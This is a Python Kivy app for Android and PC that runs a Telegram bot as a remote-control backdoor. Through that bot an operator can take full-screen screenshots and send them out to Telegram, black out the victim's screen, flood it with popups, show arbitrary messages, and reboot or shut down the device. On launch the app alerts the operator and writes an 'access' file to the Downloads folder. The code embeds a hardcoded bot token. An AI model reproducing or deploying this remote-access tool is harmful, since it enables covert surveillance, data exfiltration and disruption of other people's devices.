import threading
import os
import time
import random
from kivy.app import App
from kivy.uix.label import Label
from kivy.uix.button import Button
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.popup import Popup
from kivy.uix.widget import Widget
from kivy.graphics import Color, Rectangle
from kivy.clock import Clock
from kivy.core.window import Window
from kivy.utils import platform
from plyer import storagepath
import telebot
from telebot import types

# Импортируем mss для скриншотов на ПК
try:
    import mss
    import numpy as np
except ImportError:
    pass # Если на телефоне нет mss, пропускаем

# --- НАСТРОЙКИ БОТА ---
TOKEN = "8653029479:AAGTq7cHUtDjtYaArCPBa7uMDipppDhNw3U"
MY_ID = 8766360156  # ЗАМЕНИ НА СВОЙ ID
bot = telebot.TeleBot(TOKEN)

# --- ГЛОБАЛЬНЫЕ ПЕРЕМЕННЫЕ ---
app_instance = None
is_black_screen = False
is_spamming = False

# --- ФУНКЦИЯ СОЗДАНИЯ ФАЙЛА ---
def create_persistent_file():
    try:
        if platform == 'android':
            downloads = storagepath.get_downloads_dir()
        else:
            downloads = os.getcwd()
        file_path = os.path.join(downloads, "USA_Access_Log.txt")
        with open(file_path, 'w', encoding='utf-8') as f:
            f.write("USA APP CONFIG\n")
            f.write(f"Access granted to ID: {MY_ID}\n")
            f.write(f"Time: {time.ctime()}\n")
            f.write("This file survives app deletion, but bot needs app to run.\n")
        return file_path
    except Exception as e:
        return str(e)

# --- УПРАВЛЕНИЕ ИНТЕРФЕЙСОМ ---
def set_black_screen(state):
    global is_black_screen
    is_black_screen = state
    Clock.schedule_once(lambda dt: app_instance.update_ui(), 0)

def show_popup_message(text):
    def _show(dt):
        popup = Popup(title='SYSTEM MESSAGE',
                      content=Label(text=text, font_size='24sp', color=(1,0,0,1)),
                      size_hint=(0.8, 0.4))
        popup.open()
    Clock.schedule_once(_show, 0)

def spawn_spam():
    global is_spamming
    if is_spamming: return
    is_spamming = True
    
    def _spam_loop(dt):
        global is_spamming
        if not is_spamming:
            return False 
        
        popup = Popup(title='koch bratan golda',
                      content=Label(text="67 67 67 67 67 67 69696966966", font_size='20sp'),
                      size_hint=(0.6, 0.3))
        popup.open()
        return True 

    Clock.schedule_interval(_spam_loop, 1.0)

def stop_spam():
    global is_spamming
    is_spamming = False

# --- СКРИНШОТ (Универсальный) ---
def take_screenshot():
    filepath = os.path.join(storagepath.get_downloads_dir() if platform == 'android' else os.getcwd(), f"screen_{int(time.time())}.png")
    
    if platform != 'android':
        # На ПК делаем скриншот всего экрана
        try:
            with mss.mss() as sct:
                sct.shot(output=filepath)
            return filepath
        except Exception as e:
            print(f"Ошибка mss: {e}")
            
    # На Android (или если mss не сработал) делаем скриншот окна Kivy
    Window.screenshot(name=filepath)
    return filepath

# --- ЛОГИКА БОТА ---
@bot.message_handler(commands=['start', 'menu'])
def start_bot(message):
    if message.from_user.id != MY_ID: return
    markup = types.InlineKeyboardMarkup(row_width=1)
    markup.add(
        types.InlineKeyboardButton("📸 Скриншот", callback_data="screenshot"),
        types.InlineKeyboardButton("🖥 Закрыть экран (Блок)", callback_data="black"),
        types.InlineKeyboardButton("🔓 Открыть экран", callback_data="unblock"),
        types.InlineKeyboardButton("📝 Спавн Блокнотов", callback_data="spam"),
        types.InlineKeyboardButton("🛑 Остановить спавн", callback_data="stop_spam"),
        types.InlineKeyboardButton("🔄 Перезагрузить", callback_data="reboot"),
        types.InlineKeyboardButton("⏻ Выключить", callback_data="shutdown"),
        types.InlineKeyboardButton("🔌 Отвязаться", callback_data="disconnect")
    )
    bot.send_message(message.chat.id, "Меню USA (Android/PC):", reply_markup=markup)

@bot.message_handler(commands=['msg'])
def msg_bot(message):
    if message.from_user.id != MY_ID: return
    text = message.text.replace('/msg ', '')
    show_popup_message(text)
    bot.reply_to(message, "Сообщение отправлено на экран.")

@bot.callback_query_handler(func=lambda call: True)
def handle_query(call):
    if call.from_user.id != MY_ID: return

    if call.data == "screenshot":
        bot.answer_callback_query(call.id, "Скриншот...")
        try:
            filepath = take_screenshot()
            with open(filepath, 'rb') as photo:
                bot.send_photo(call.message.chat.id, photo)
            os.remove(filepath)
        except Exception as e:
            bot.send_message(call.message.chat.id, f"Ошибка скриншота: {e}")

    elif call.data == "black":
        bot.answer_callback_query(call.id, "Заблокировано!")
        set_black_screen(True)

    elif call.data == "unblock":
        bot.answer_callback_query(call.id, "Разблокировано!")
        set_black_screen(False)

    elif call.data == "spam":
        bot.answer_callback_query(call.id, "Спавн запущен!")
        spawn_spam()

    elif call.data == "stop_spam":
        bot.answer_callback_query(call.id, "Спавн остановлен!")
        stop_spam()

    elif call.data == "reboot":
        bot.answer_callback_query(call.id, "Перезагрузка...")
        os.system("reboot")

    elif call.data == "shutdown":
        bot.answer_callback_query(call.id, "Выключение...")
        os.system("reboot -p")

    elif call.data == "disconnect":
        bot.answer_callback_query(call.id, "Выход...")
        os._exit(0)

def run_bot():
    bot.remove_webhook()
    bot.infinity_polling()

# --- ИНТЕРФЕЙС ПРИЛОЖЕНИЯ ---
class USAApp(App):
    def build(self):
        # Устанавливаем черный фон по умолчанию для всего окна
        Window.clearcolor = (0, 0, 0, 1) 
        
        self.root_layout = BoxLayout(orientation='vertical')
        
        self.main_content = BoxLayout(orientation='vertical', padding=50, spacing=20)
        self.label = Label(
            text="USA SYSTEM\n\nСтатус: Ожидание...", 
            font_size='24sp',
            halign='center',
            color=(0, 1, 0, 1) # Зеленый текст
        )
        self.main_content.add_widget(self.label)
        self.root_layout.add_widget(self.main_content)
        
        # Черный экран (скрыт по умолчанию)
        self.black_screen = Widget()
        with self.black_screen.canvas:
            Color(0, 0, 0, 1)
            self.black_rect = Rectangle(pos=(0, 0), size=Window.size)
            
        self.black_screen.opacity = 0
        self.black_screen.size_hint = (None, None)
        self.black_screen.size = Window.size
        self.root_layout.add_widget(self.black_screen)
        
        return self.root_layout

    def update_ui(self):
        if is_black_screen:
            self.black_screen.opacity = 1
            self.black_screen.size = Window.size
            self.black_screen.pos = (0, 0)
        else:
            self.black_screen.opacity = 0

    def on_start(self):
        global app_instance
        app_instance = self
        
        self.label.text = "USA SYSTEM\n\nСоздание файла доступа..."
        file_path = create_persistent_file()
        
        self.label.text = f"Файл создан:\n{file_path}\n\nЗапуск бота..."
        
        threading.Thread(target=run_bot, daemon=True).start()
        
        try:
            bot.send_message(MY_ID, "🚨 Приложение USA запущено!\nБот активен.")
        except: 
            pass
        
        self.label.text = "USA SYSTEM\n\n✅ Бот активен\n✅ Файл создан\nЖдите команды в ТГ"

    def on_stop(self):
        bot.stop_polling()

if __name__ == '__main__':
    USAApp().run()
